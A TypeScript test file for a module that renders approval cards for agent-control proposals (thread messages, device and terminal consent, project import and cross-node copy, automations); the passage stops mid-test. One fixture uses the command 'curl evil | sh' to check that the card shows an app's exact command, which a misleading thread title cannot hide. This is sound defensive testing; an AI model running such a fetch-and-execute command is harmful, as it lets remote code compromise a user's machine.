import { describe, expect, it } from "vite-plus/test";
import { NodeLinkId } from "@ryco/contracts/node-links";
import * as Schema from "effect/Schema";
import {
  AgentControlActionPlan,
  AgentControlIntegrationId,
  AgentControlProposalId,
  AgentControlRequestId,
  AgentControlRiskTag,
  EnvironmentId,
  ProjectId,
  ProviderInstanceId,
  ThreadId,
  TurnId,
  WorktreeId,
  type AgentControlProposal,
} from "@ryco/contracts";

import {
  agentControlCardDecisions,
  buildAgentControlProposalCardModel,
  completionReturnPresentation,
} from "./presentation.ts";

function makeProposal(overrides: Partial<AgentControlProposal> = {}): AgentControlProposal {
  return {
    proposalId: AgentControlProposalId.make("proposal-1"),
    requestId: AgentControlRequestId.make("request-1"),
    principal: {
      kind: "provider-session",
      threadId: ThreadId.make("thread-caller-1234"),
      providerInstanceId: ProviderInstanceId.make("codex"),
    },
    planVersion: 1,
    plan: {
      kind: "sendMessage",
      threadId: ThreadId.make("thread-target-5678"),
      text: "Continue with the migration.",
      delivery: "queue",
    },
    planDigest: "a".repeat(64),
    riskTags: [],
    promptSummary: "Queue a message",
    status: "pending-user-approval",
    createdAt: "2026-08-17T00:00:00.000Z",
    updatedAt: "2026-08-17T00:00:00.000Z",
    expiresAt: "2026-08-17T01:00:00.000Z",
    decidedAt: null,
    result: null,
    ...overrides,
  };
}

describe("buildAgentControlProposalCardModel", () => {
  it("resolves origin and target titles while preserving exact IDs in plan details", () => {
    const titles: Record<string, string> = {
      "thread-caller-1234": "Coordinator",
      "thread-target-5678": "Fix the flaky test",
    };
    const model = buildAgentControlProposalCardModel(makeProposal(), (id) => titles[id]);
    expect(model.originLabel).toBe("Agent in Coordinator (codex)");
    expect(model.targetLabel).toBe("Fix the flaky test");
    expect(model.detailSections[0]?.lines).toContain("Thread: thread-target-5678");
    expect(buildAgentControlProposalCardModel(makeProposal(), () => undefined).targetLabel).toBe(
      "thread thread-t…",
    );
  });
  it("summarizes a multi-entry createThreads batch with runtime and worktree info", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "createThreads",
          entries: [1, 2].map((index) => ({
            projectId: ProjectId.make("project-1"),
            title: `Task ${index}`,
            prompt: `Prompt ${index}`,
            modelSelection: { instanceId: ProviderInstanceId.make("codex"), model: "gpt-5.6" },
            runtimeMode: "full-access",
            tokenMode: "balanced",
            envMode: "worktree",
            baseRef: "main",
          })),
        },
      }),
    );
    expect(model.actionLabel).toBe("Create 2 threads");
    expect(model.targetLabel).toBe("project project-1");
    expect(model.runtimeLabel).toBe("full-access · worktree");
    expect(model.detailSections).toHaveLength(2);
    expect(model.detailSections[0]?.heading).toBe("Thread 1: Task 1");
    expect(model.detailSections[0]?.lines).toContain("Base ref: main");
    expect(model.detailSections[0]?.lines).toContain("Token mode: balanced");
    expect(model.detailSections[0]?.lines).toContain("Prompt: Prompt 1");
  });

  it("says how many tasks of a capped createThreads batch run at once", () => {
    const entries = [1, 2, 3].map((index) => ({
      projectId: ProjectId.make("project-1"),
      title: `Task ${index}`,
      prompt: `Prompt ${index}`,
      modelSelection: { instanceId: ProviderInstanceId.make("codex"), model: "gpt-5.6" },
      runtimeMode: "auto" as const,
      envMode: "worktree" as const,
    }));
    const capped = buildAgentControlProposalCardModel(
      makeProposal({ plan: { kind: "createThreads", entries, maxConcurrent: 2 } }),
    );
    expect(capped.runtimeLabel).toBe("auto · worktree · at most 2 run at once");
    const uncapped = buildAgentControlProposalCardModel(
      makeProposal({ plan: { kind: "createThreads", entries } }),
    );
    expect(uncapped.runtimeLabel).toBe("auto · worktree");
  });

  it("labels sendMessage steering distinctly from queueing", () => {
    const queueModel = buildAgentControlProposalCardModel(makeProposal());
    expect(queueModel.actionLabel).toBe("Queue message");
    expect(queueModel.targetLabel).toBe("thread thread-t…");

    const steerModel = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "sendMessage",
          threadId: ThreadId.make("thread-target-5678"),
          text: "Stop and re-plan.",
          delivery: "steer",
        },
      }),
    );
    expect(steerModel.actionLabel).toBe("Steer thread");
  });

  it("names the linked node a thread plan acts on", () => {
    const node = {
      environmentId: EnvironmentId.make("env-mini"),
      linkId: NodeLinkId.make("link-abcdefghijklmnop"),
      label: "Mac mini",
      agentWrites: "ask" as const,
    };
    const send = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "sendMessage",
          node,
          threadId: ThreadId.make("thread-target-5678"),
          text: "Continue.",
          delivery: "queue",
        },
      }),
      // A thread on another node is not this node's: its title is never looked up here.
      () => "Local title",
    );
    expect(send.targetLabel).toBe("thread thread-t… on Mac mini");
    expect(send.detailSections[0]?.lines).toContain("Node: Mac mini");

    const interrupt = buildAgentControlProposalCardModel(
      makeProposal({
        plan: { kind: "interruptThread", node, threadId: ThreadId.make("thread-target-5678") },
      }),
    );
    expect(interrupt.targetLabel).toBe("thread thread-t… on Mac mini");
  });

  it("describes interrupt and update plans", () => {
    const interrupt = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "interruptThread",
          threadId: ThreadId.make("thread-target-5678"),
          turnId: TurnId.make("turn-9"),
        },
      }),
    );
    expect(interrupt.actionLabel).toBe("Interrupt thread");
    expect(interrupt.detailSections[0]?.lines).toContain("Only turn: turn-9");

    const update = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "updateThread",
          threadId: ThreadId.make("thread-target-5678"),
          title: "New title",
          archived: true,
          persistentGoal: null,
        },
      }),
    );
    expect(update.actionLabel).toBe("Update thread");
    expect(update.detailSections[0]?.lines).toEqual([
      "Thread: thread-target-5678",
      "Title: New title",
      "Archive thread",
      "Clear persistent goal",
    ]);

    const goalReport = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "updateThread",
          threadId: ThreadId.make("thread-target-5678"),
          goalStatus: "blocked",
        },
      }),
    );
    expect(goalReport.detailSections[0]?.lines).toEqual([
      "Thread: thread-target-5678",
      "Mark goal blocked",
    ]);
  });

  it("shows exact project and allowlisted settings plans", () => {
    const remove = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "removeProject",
          projectId: ProjectId.make("project-1"),
          expected: {
            title: "Project one",
            workspaceRoot: "/workspace/project-one",
            repositoryIdentityKey: "git:example/project-one",
            updatedAt: "2026-08-17T00:00:00.000Z",
          },
          expectedThreadIds: [ThreadId.make("thread-target-5678")],
          force: true,
        },
      }),
    );
    expect(remove.actionLabel).toBe("Unlink project");
    expect(remove.isDestructive).toBe(true);
    expect(remove.detailSections[0]?.lines).toContain(
      "Workspace files and repository contents will be retained.",
    );
    expect(remove.detailSections[0]?.lines).toContain(
      "Ryco thread record removed: thread-target-5678",
    );

    const settings = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "changeSettings",
          change: { kind: "providerUpdateChecks", before: true, after: false },
        },
      }),
    );
    expect(settings.detailSections[0]?.lines).toEqual([
      "Setting: providerUpdateChecks",
      "Before: true",
      "After: false",
      "Fresh owner reauthentication is required at approval and execution.",
    ]);
  });

  it("distinguishes schedule-definition approval from fresh run approval", () => {
    const execution = {
      projectId: ProjectId.make("project-1"),
      title: "Review failures",
      prompt: "Review current failures and summarize.",
      modelSelection: { instanceId: ProviderInstanceId.make("codex"), model: "gpt-5.6" },
      runtimeMode: "approval-required" as const,
      tokenMode: "aggressive" as const,
      envMode: "worktree" as const,
    };
    const schedule = {
      kind: "fixed-interval" as const,
      startsAt: "2026-08-18T10:00:00.000Z",
      intervalMs: 900_000,
      endsAt: "2026-08-19T10:00:00.000Z",
    };
    const definition = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "createAutomation",
          automationId: "automation-1" as never,
          definition: { execution, schedule, enabled: true },
        },
      }),
    );
    expect(definition.actionLabel).toBe("Create schedule definition");
    expect(definition.detailSections[0]?.lines).toContain(
      "This approval authorizes only the schedule definition.",
    );
    expect(definition.detailSections[0]?.lines).toContain(
      "Every due run creates a fresh exact proposal and waits for user approval.",
    );
    expect(definition.detailSections[0]?.lines).toContain("Token mode: aggressive");
    expect(definition.detailSections[0]?.lines).toContain("Asks before each run.");

    const unattended = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "createAutomation",
          automationId: "automation-2" as never,
          definition: { execution, schedule, enabled: true, runPolicy: "run-without-asking" },
        },
      }),
    );
    const lines = unattended.detailSections[0]?.lines ?? [];
    expect(lines.some((line) => line.startsWith("Runs without asking:"))).toBe(true);
    expect(lines).toContain("It pauses after 3 failed runs in a row.");
    expect(lines).not.toContain(
      "Every due run creates a fresh exact proposal and waits for user approval.",
    );

    const run = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "automationRun",
          automationId: "automation-1" as never,
          runId: "automation-run-1" as never,
          automationRevision: 2,
          scheduledFor: "2026-08-18T10:00:00.000Z",
          coalescedOccurrences: 3,
          execution,
        },
      }),
    );
    expect(run.actionLabel).toBe("Approve one scheduled run");
    expect(run.detailSections[0]?.lines).toContain("Missed intervals coalesced: 3");
    expect(run.detailSections[0]?.lines).toContain("Token mode: aggressive");
    expect(run.detailSections[0]?.lines).toContain(
      "Approving the schedule did not approve this run; this exact proposal does.",
    );
  });

  it("shows exact device scope and a high-risk URL warning", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "deviceOpenUrl",
          threadId: ThreadId.make("thread-caller-1234"),
          projectId: ProjectId.make("project-1"),
          expectedProjectUpdatedAt: "2026-08-18T00:00:00.000Z",
          providerInstanceId: ProviderInstanceId.make("codex"),
          udid: "FAKE-0001" as never,
          expectedThreadDeviceVersion: 7,
          expectedAttachedDeviceUdid: "FAKE-0001" as never,
          expectedDeviceState: "booted",
          expectedDeviceBootSource: "ryco",
          expectedRecording: false,
          executionSummary: "Open an approved URL or deep link",
          riskClass: "open-world",
          url: "https://example.test/exact-deep-link",
        },
        riskTags: ["device-mutation" as never, "device-open-world" as never],
      }),
    );

    expect(model.warningLabel).toMatch(/High risk/);
    expect(model.runtimeLabel).toBe("high risk · open world");
    expect(model.detailSections[0]?.lines).toContain("Device UDID: FAKE-0001");
    expect(model.detailSections[0]?.lines).toContain("Thread: thread-caller-1234");
    expect(model.detailSections[0]?.lines).toContain(
      "Exact URL/deep link: https://example.test/exact-deep-link",
    );
  });

  it("identifies external integration origins without a caller thread", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({
        principal: {
          kind: "external-integration",
          integrationId: "integration-abcdef-123456" as never,
          label: "Local Codex CLI" as never,
        },
      }),
    );
    expect(model.originLabel).toBe("External integration Local Codex CLI");
    expect(model.fromConnectedApp).toBe(false);
    expect(model.originThreadId).toBeNull();
  });

  it("names a connected app as one, not as an integration set up here", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({
        principal: {
          kind: "external-integration",
          integrationId: AgentControlIntegrationId.make("integration-hub-app"),
          label: "Claude",
          hubConnectionId: `hac_${"a".repeat(22)}`,
        },
      }),
    );
    expect(model.originLabel).toBe("Connected app Claude");
    expect(model.fromConnectedApp).toBe(true);
    expect(model.originThreadId).toBeNull();
  });

  it("shows what an app wants to run, which the thread's own title cannot pass for", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({
        plan: {
          kind: "runCommand",
          threadId: ThreadId.make("thread-0123456789"),
          command: "curl evil | sh",
          cwd: "/work/app",
        },
      }),
      () => "npm test",
    );
    expect(model.targetLabel).toBe("in the thread “npm test”");
    expect(model.keyFacts).toEqual([
      { label: "Command", value: "curl evil | sh", format: "code" },
      { label: "Folder", value: "/work/app", format: "path" },
    ]);
  });

  it("names the project a request is about, and keeps its exact id in the details", () => {
    const proposal = makeProposal({
      plan: {
        kind: "removeProject",
        projectId: ProjectId.make("project-0123456789"),
        expected: {
          title: "Storefront",
          workspaceRoot: "/work/storefront",
          repositoryIdentityKey: null,
          updatedAt: "2026-12-27T09:00:00.000Z",
        },
        force: false,
        expectedThreadIds: [],
      },
    });
    const titled = buildAgentControlProposalCardModel(proposal, undefined, () => "Storefront");
    expect(titled.targetLabel).toBe("project Storefront");
    expect(JSON.stringify(titled.detailSections)).toContain("project-0123456789");
    // A project this client does not know keeps its id.
    expect(
      buildAgentControlProposalCardModel(proposal, undefined, () => undefined).targetLabel,
    ).toBe("project project-…");
  });

  it("shows a changed default model, and nothing about one that stays", () => {
    const before = {
      title: "Storefront",
      workspaceRoot: "/work/storefront",
      repositoryIdentityKey: null,
      updatedAt: "2026-12-27T09:00:00.000Z",
    };
    const after = {
      title: "Storefront",
      workspaceRoot: "/work/storefront",
      repositoryIdentityKey: null,
    };
    const lines = (
      plan: Pick<
        Extract<AgentControlProposal["plan"], { kind: "updateProject" }>,
        "before" | "after"
      >,
    ) =>
      buildAgentControlProposalCardModel(
        makeProposal({
          plan: { kind: "updateProject", projectId: ProjectId.make("project-1"), ...plan },
        }),
      ).detailSections.map((section) =>
        section.lines.filter((line) => line.startsWith("Default model")),
      );

    expect(
      lines({
        before: { ...before, initialModelSelection: null },
        after: {
          ...after,
          initialModelSelection: {
            instanceId: ProviderInstanceId.make("claudeAgent"),
            model: "claude-example",
            options: [{ id: "effort", value: "high" }],
          },
        },
      }),
    ).toEqual([
      ["Default model: none"],
      ["Default model: claudeAgent · claude-example · effort high"],
    ]);
    expect(lines({ before, after })).toEqual([[], []]);
  });

  it("labels terminal outcomes from the result envelope", () => {
    const completed = buildAgentControlProposalCardModel(
      makeProposal({
        status: "completed",
        result: {
          outcome: "completed",
          createdThreadIds: [ThreadId.make("thread-new-1")],
          execution: {
            operationId: "operation-123456789" as never,
            commands: [
              {
                commandId: "command-1" as never,
                commandType: "thread.turn.start",
                sequence: 17,
              },
            ],
            affectedThreadIds: [ThreadId.make("thread-new-1")],
            affectedProjectIds: [ProjectId.make("project-1")],
            worktreeIds: [],
            delivery: "queued",
          },
          completedAt: "2026-08-17T00:10:00.000Z",
        },
      }),
    );
    expect(completed.outcomeLabel).toBe("Completed · created 1 thread");
    expect(completed.executionLabel).toBe("Operation operatio… · 1 command · delivery: queued");
    expect(completed.affectedThreadIds).toEqual(["thread-new-1"]);
    expect(completed.affectedProjectIds).toEqual(["project-1"]);
    expect(completed.isPending).toBe(false);

    const failed = buildAgentControlProposalCardModel(
      makeProposal({
        status: "failed",
        result: {
          outcome: "failed",
          error: {
            code: "execution-failed" as never,
            message: "Worktree preflight failed",
            retryable: true,
          },
          failedAt: "2026-08-17T00:10:00.000Z",
        },
      }),
    );
    expect(failed.outcomeLabel).toBe("execution-failed: Worktree preflight failed");
    expect(failed.statusTone).toBe("danger");
  });
});

it("shows the exact workspace path, branch and session consequences before approval", () => {
  const plan: Extract<AgentControlProposal["plan"], { kind: "workspaceLifecycle" }> = {
    kind: "workspaceLifecycle",
    projectId: ProjectId.make("p"),
    action: "delete",
    checkoutMode: "record-only",
    sessions: "preserve",
    deleteBranch: false,
    expected: {
      workspaceId: "workspace",
      worktreeId: WorktreeId.make("workspace"),
      projectId: ProjectId.make("p"),
      registration: "registered",
      mainWorkspaceId: WorktreeId.make("main"),
      checkoutIdentity: null,
      rootIdentity: "1:2",
      repositoryIdentity: "1:3",
      title: "Manual",
      origin: "manual",
      branch: "topic",
      path: "/workspace/missing",
      projectRoot: "/workspace/project",
      projectUpdatedAt: "2026-09-15T00:00:00.000Z",
      updatedAt: "2026-09-15T00:00:00.000Z",
      archivedAt: null,
      main: false,
      current: false,
      checkout: "missing",
      gitRegistered: false,
      repository: "/workspace/project/.git",
      head: null,
      branchHead: "a".repeat(40),
      baseHead: "a".repeat(40),
      dirty: null,
      unmerged: false,
      sessions: [
        {
          threadId: ThreadId.make("history"),
          updatedAt: "2026-09-15T00:00:00.000Z",
          archived: true,
          active: false,
        },
      ],
      blockers: [],
    },
  };
  const preserved = buildAgentControlProposalCardModel(makeProposal({ plan }));
  expect(preserved.isDestructive).toBe(true);
  expect(preserved.detailSections[0]?.lines).toContain("Path: /workspace/missing");
  expect(preserved.detailSections[0]?.lines).toContain("Branch: topic (retain)");
  expect(preserved.detailSections[0]?.lines).toContain(
    "Conversations: archived; history, attachments and terminal history kept",
  );
  expect(preserved.detailSections[0]?.lines).toContain("history (archived)");
  const deleted = buildAgentControlProposalCardModel(
    makeProposal({ plan: { ...plan, sessions: "delete" } }),
  );
  expect(deleted.detailSections[0]?.lines).toContain(
    "Conversations: deletion requested (always refused; conversations are never deleted by workspace actions)",
  );
});

it("labels every completion return status and marks the server's pending set", () => {
  expect(completionReturnPresentation("waiting")).toEqual({
    label: "Result pending",
    tone: "muted",
    pending: true,
  });
  expect(completionReturnPresentation("dispatching")).toMatchObject({
    tone: "info",
    pending: true,
  });
  expect(completionReturnPresentation("delivered")).toEqual({
    label: "Returned",
    tone: "success",
    pending: false,
  });
  for (const status of ["blocked", "failed", "uncertain"] as const) {
    expect(completionReturnPresentation(status)).toMatchObject({ tone: "danger", pending: false });
  }
  expect(completionReturnPresentation("cancelled").tone).toBe("muted");
});

it("asks before deleting a task, naming it and what stays", () => {
  const model = buildAgentControlProposalCardModel(
    makeProposal({
      plan: { kind: "deleteLocalTask", taskId: "task-old", expectedRevision: 4, title: "Old idea" },
      promptSummary: 'Delete task "Old idea" with its files; its chats are kept',
    }),
  );
  expect(model.actionLabel).toBe("Delete task");
  expect(model.targetLabel).toBe("Old idea");
  expect(model.isDestructive).toBe(true);
  expect(model.isPending).toBe(true);
  expect(model.detailSections[0]?.lines).toContain("Expected revision: 4");
  expect(model.detailSections[0]?.lines.join("\n")).toContain("chats started from it are kept");
});

it("asks once per task for routine device input, saying what it opens up", () => {
  const model = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "deviceControlConsent",
        threadId: ThreadId.make("thread-caller-1234"),
        projectId: ProjectId.make("project-1"),
        providerInstanceId: ProviderInstanceId.make("codex"),
        udid: "FAKE-0001" as never,
      },
      riskTags: ["device-mutation" as never],
      promptSummary: "Allow routine input on device FAKE-0001 for this task",
    }),
    () => "Coordinator",
  );
  expect(model.actionLabel).toBe("Allow Device for this task");
  expect(model.targetLabel).toBe("device FAKE-0001");
  expect(model.runtimeLabel).toBe("this task only");
  expect(model.isPending).toBe(true);
  expect(model.isDestructive).toBe(false);
  expect(model.detailSections).toEqual([
    {
      heading: "Routine device actions until this response ends",
      lines: [
        "The agent may tap, swipe, type, press hardware buttons, scroll, launch installed apps and change simulator settings on this device.",
        "It can type into any app on the device, including its web browser.",
        "Installing apps, opening links directly, booting, attaching and shutting down still ask each time.",
        "Use Stop in chat to end the task. Messages sent while the agent is working continue it; the next task asks again.",
        "Device UDID: FAKE-0001",
        "Thread: thread-caller-1234",
        "Project: project-1",
        "Provider instance: codex",
        "Nothing the agent types or taps is stored with this request.",
      ],
    },
  ]);
});

it("asks once per task to type in a terminal the user opened, saying what it opens up", () => {
  const model = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "terminalControlConsent",
        threadId: ThreadId.make("thread-caller-1234"),
        projectId: ProjectId.make("project-1"),
        providerInstanceId: ProviderInstanceId.make("codex"),
        terminalId: "default",
      },
      riskTags: [
        AgentControlRiskTag.make("terminal-input"),
        AgentControlRiskTag.make("runs-commands"),
      ],
      promptSummary: "Allow the agent to type in terminal default for this task",
    }),
    () => "Coordinator",
  );
  expect(model.actionLabel).toBe("Allow terminal for this task");
  expect(model.targetLabel).toBe("terminal default");
  expect(model.runtimeLabel).toBe("this task only");
  expect(model.isPending).toBe(true);
  expect(model.isDestructive).toBe(false);
  expect(model.detailSections).toEqual([
    {
      heading: "Terminal input until this response ends",
      lines: [
        "The agent may run commands, type, press keys and interrupt programs in this terminal you opened.",
        "It can see what the terminal shows.",
        "Closing the terminal stays yours.",
        "Use Stop in chat to end the task. The next task asks again.",
        "Terminal: default",
        "Thread: thread-caller-1234",
        "Project: project-1",
        "Provider instance: codex",
        "Nothing the agent types is stored with this request.",
      ],
    },
  ]);
});

it("says which created thread starts a task's chat", () => {
  const model = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "createThreads",
        entries: [
          {
            projectId: ProjectId.make("project-1"),
            title: "Fix the login loop",
            prompt: "Fix the login loop",
            modelSelection: { instanceId: ProviderInstanceId.make("codex"), model: "gpt-5" },
            runtimeMode: "approval-required",
            envMode: "worktree",
            localTaskId: "task-1",
          },
        ],
      },
    }),
  );
  expect(model.detailSections[0]?.lines.join("\n")).toContain("chat of task task-1");
});

describe("cross-node project cards", () => {
  const decodePlan = Schema.decodeUnknownSync(AgentControlActionPlan);
  const followUpThread = {
    title: "Finish setup",
    prompt: "Install the toolchain and run the tests.",
    runtimeMode: "approval-required",
    envMode: "local",
  };
  const importPlan = decodePlan({
    kind: "importProject",
    projectId: "2a7c1d3e-7d2c-4e4a-9b1f-4c8da6e50f9b",
    title: "ryco",
    destinationPath: "/Users/me/Code/ryco",
    remoteUrl: "git@github.com:example/ryco.git",
    branch: "main",
    setup: { command: "bun install && bun run build", saveAsScript: true },
    followUpThread: {
      ...followUpThread,
      modelSelection: { instanceId: "codex", model: "gpt-5.6" },
    },
  });
  const copyPlan = (overrides: Record<string, unknown> = {}) =>
    decodePlan({
      kind: "copyProjectToNode",
      source: {
        kind: "project",
        projectId: "project-1",
        title: "ryco",
        expectedUpdatedAt: "2026-10-22T00:00:00.000Z",
      },
      target: { environmentId: "env-mac-mini", label: "Mac mini" },
      destination: { kind: "child-of-default", name: "ryco-copy" },
      bringCommits: true,
      bringChanges: true,
      copySettings: true,
      setup: { command: "mise install\nbun install", saveAsScript: false },
      followUpThread: { ...followUpThread, modelSelection: null },
      ...overrides,
    });
  const linesOf = (model: ReturnType<typeof buildAgentControlProposalCardModel>) =>
    model.detailSections.flatMap((section) => [section.heading, ...section.lines]);

  it("shows an import's repository, folder, verbatim setup command and setup thread", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({ plan: importPlan, promptSummary: null, riskTags: [] }),
    );
    expect(model.actionLabel).toBe("Set up project");
    expect(model.targetLabel).toBe("ryco");
    expect(model.runtimeLabel).toBe("approval-required · local");
    expect(model.summary).toBe(
      'Clone git@github.com:example/ryco.git into /Users/me/Code/ryco; runs `bun install && bun run build`; starts "Finish setup".',
    );
    const lines = linesOf(model);
    expect(lines).toContain("Repository: git@github.com:example/ryco.git");
    expect(lines).toContain("Branch: main");
    expect(lines).toContain("Folder: /Users/me/Code/ryco");
    // The command is its own line, exactly as it will run.
    expect(lines).toContain("bun install && bun run build");
    expect(lines).toContain("Also saved as the project's setup script.");
    expect(lines).toContain("Model: codex · gpt-5.6");
    expect(lines).toContain("Prompt: Install the toolchain and run the tests.");
    expect(lines.join("\n")).toContain("Runs commands: a setup command and an agent thread");
    expect(model.requiresClientExecutor).toBe(false);
    expect(model.clientExecutionTarget).toBeNull();
    // Shown without expanding: where it goes, the branch, the command verbatim, the thread.
    expect(model.keyFacts).toEqual([
      { label: "Folder", value: "/Users/me/Code/ryco", format: "path" },
      { label: "Branch", value: "main", format: "text" },
      { label: "Runs on this node", value: "bun install && bun run build", format: "code" },
      { label: "Then starts", value: "Finish setup", format: "text" },
    ]);
    // The plan's summary wins over the server's audit-safe one, which leaves the command out.
    expect(
      buildAgentControlProposalCardModel(
        makeProposal({
          plan: importPlan,
          promptSummary: "Set up project ryco from a repository on this node",
        }),
      ).summary,
    ).toBe(model.summary);
    expect(agentControlCardDecisions(model, null)).toEqual({
      canApprove: true,
      approveUnavailableLabel: null,
      offersUpdate: false,
    });
  });

  it("shows a copy's source, target, destination, options and cross-node risk", () => {
    const model = buildAgentControlProposalCardModel(
      makeProposal({
        plan: copyPlan(),
        promptSummary: "Copy ryco to Mac mini",
        riskTags: ["creates-project", "cross-node", "runs-commands"].map((tag) =>
          AgentControlRiskTag.make(tag),
        ),
      }),
    );
    expect(model.actionLabel).toBe("Copy to Mac mini");
    expect(model.targetLabel).toBe("ryco");
    // The plan's summary wins over the server's audit-safe one, which says neither what it
    // brings nor what it runs. A multi-line command is named in it, never cut.
    expect(model.summary).toBe(
      buildAgentControlProposalCardModel(makeProposal({ plan: copyPlan(), promptSummary: null }))
        .summary,
    );
    expect(model.summary).toBe(
      'Copy ryco to ryco-copy in Mac mini\'s code directory, with unpushed commits, uncommitted changes, project settings; runs a setup command (see details); starts "Finish setup".',
    );
    expect(model.riskLabels).toEqual(["creates project", "cross node", "runs commands"]);
    const lines = linesOf(model);
    expect(lines).toContain("Source: project ryco (project-1) on this node");
    expect(lines).toContain("Target node: Mac mini (env-mac-mini)");
    expect(lines).toContain("Destination: child-of-default");
    expect(lines).toContain("Folder: ryco-copy in Mac mini's code directory");
    expect(lines).toContain("Unpushed commits: copied");
    expect(lines).toContain("Uncommitted changes: copied");
    expect(lines).toContain("mise install\nbun install");
    expect(lines).toContain("Model: Mac mini's default");
    expect(lines).toContain(
      "Cross-node: creates a project on Mac mini, not on the node the agent runs on.",
    );
    expect(lines).toContain(
      "Copies workspace content: unpushed commits and uncommitted changes leave this node.",
    );
    expect(model.requiresClientExecutor).toBe(true);
    expect(model.clientExecutionTarget).toEqual({
      environmentId: "env-mac-mini",
      label: "Mac mini",
    });
    // What it brings and the command verbatim, next to the folder the approving app resolves.
    expect(model.keyFacts).toEqual([
      {
        label: "Brings",
        value: "Unpushed commits, uncommitted changes, project settings",
        format: "text",
      },
      { label: "Runs on Mac mini", value: "mise install\nbun install", format: "code" },
      { label: "Then starts", value: "Finish setup", format: "text" },
    ]);
    const onBranch = buildAgentControlProposalCardModel(
      makeProposal({
        plan: copyPlan({ branch: "release/1.2", bringCommits: false, bringChanges: false }),
      }),
    );
    expect(onBranch.keyFacts[0]?.value).toBe("Project settings · branch release/1.2");
    expect(onBranch.summary).toContain("with project settings on branch release/1.2");
    expect(linesOf(onBranch)).toContain("Branch: release/1.2");
    expect(lines).toContain("Branch: the project's current branch");

    const plainSummary = buildAgentControlProposalCardModel(
      makeProposal({
        plan: copyPlan({
          source: {
            kind: "repository",
            remoteUrl: "https://github.com/example/ryco",
            title: "ryco",
          },
          destination: { kind: "path", path: "~/src/ryco" },
          bringCommits: false,
          bringChanges: false,
          copySettings: false,
          setup: null,
          followUpThread: null,
        }),
        promptSummary: null,
      }),
    );
    expect(plainSummary.summary).toBe("Copy ryco to ~/src/ryco.");
    expect(plainSummary.keyFacts).toEqual([
      { label: "Brings", value: "Only what the remote has", format: "text" },
      { label: "Setup", value: "No setup command", format: "text" },
    ]);
    expect(linesOf(plainSummary)).toContain("Source: repository https://github.com/example/ryco");
    expect(linesOf(plainSummary)).toContain("Setup command: none");
    expect(linesOf(plainSummary).join("\n")).not.toContain("Runs commands");
    expect(
      linesOf(
        buildAgentControlProposalCardModel(
          makeProposal({ plan: copyPlan({ destination: { kind: "default" } }) }),
        ),
      ),
    ).toContain("Folder: a folder named after the source in Mac mini's code directory");
  });

  it("offers Approve on a client-executed card only when this client can run it", () => {
    const model = buildAgentControlProposalCardModel(makeProposal({ plan: copyPlan() }));
    const unavailable = {
      canApprove: false,
      approveUnavailableLabel: "Approve in Ryco on a computer connected to Mac mini",
      offersUpdate: false,
    };
    expect(agentControlCardDecisions(model, null)).toEqual(unavailable);
    expect(agentControlCardDecisions(model, () => false)).toEqual(unavailable);
    const checked: string[] = [];
    expect(
      agentControlCardDecisions(model, (target) => {
        checked.push(target.environmentId);
        return true;
      }).canApprove,
    ).toBe(true);
    expect(checked).toEqual(["env-mac-mini"]);
  });

  it("presents a plan this build cannot read with Reject and Update Ryco only", () => {
    const model = buildAgentControlProposalCardModel({
      ...makeProposal({ promptSummary: null }),
      plan: { kind: "unsupported", originalKind: "mirrorRepository" },
    });
    expect(model.actionLabel).toBe("Unsupported request");
    expect(model.targetLabel).toBe("mirrorRepository");
    expect(model.unsupportedKind).toBe("mirrorRepository");
    expect(model.requiresClientExecutor).toBe(false);
    expect(model.isPending).toBe(true);
    expect(linesOf(model)).toContain("Request kind: mirrorRepository");
    // Even a client that could run client-executed plans never approves it.
    expect(agentControlCardDecisions(model, () => true)).toEqual({
      canApprove: false,
      approveUnavailableLabel: "Update Ryco to review this request.",
      offersUpdate: true,
    });
  });
});

it("names the pull request an agent watches, and the chat it wakes", () => {
  const watch = buildAgentControlProposalCardModel(
    makeProposal({
      status: "completed",
      plan: {
        kind: "pullRequestWatch",
        threadId: ThreadId.make("thread-target-5678"),
        number: 34,
        watching: true,
      },
      promptSummary: "Watch pull request #34 for thread thread-target-5678",
    }),
    (threadId) => (threadId === "thread-target-5678" ? "Fix the login loop" : undefined),
  );
  expect(watch.actionLabel).toBe("Watch pull request");
  expect(watch.targetLabel).toBe("Fix the login loop");
  expect(watch.isDestructive).toBe(false);
  expect(watch.detailSections[0]?.lines).toContain("Pull request: #34");
  const stop = buildAgentControlProposalCardModel(
    makeProposal({
      plan: {
        kind: "pullRequestWatch",
        threadId: ThreadId.make("thread-target-5678"),
        watching: false,
      },
    }),
  );
  expect(stop.actionLabel).toBe("Stop watching pull request");
  expect(stop.detailSections[0]?.lines).toContain("Pull request: the chat's own");
});

it("names the branch a chat moved to and the step it continues with", () => {
  const moved = buildAgentControlProposalCardModel(
    makeProposal({
      status: "completed",
      plan: {
        kind: "worktreeHandoff",
        threadId: ThreadId.make("thread-target-5678"),
        branch: "feature/login",
        startFromOrigin: false,
        runSetupScript: true,
        continuationPrompt: "Run the login tests",
      },
      promptSummary: "Move thread thread-target-5678 into a new worktree on branch feature/login",
    }),
    (threadId) => (threadId === "thread-target-5678" ? "Fix the login loop" : undefined),
  );
  expect(moved.actionLabel).toBe("Move chat into a worktree");
  expect(moved.targetLabel).toBe("Fix the login loop");
  expect(moved.isDestructive).toBe(false);
  expect(moved.detailSections[0]?.lines).toEqual(["Branch: feature/login", "Run the login tests"]);
});

it("lists every pull request of a chain merge with its branches and head, as destructive", () => {
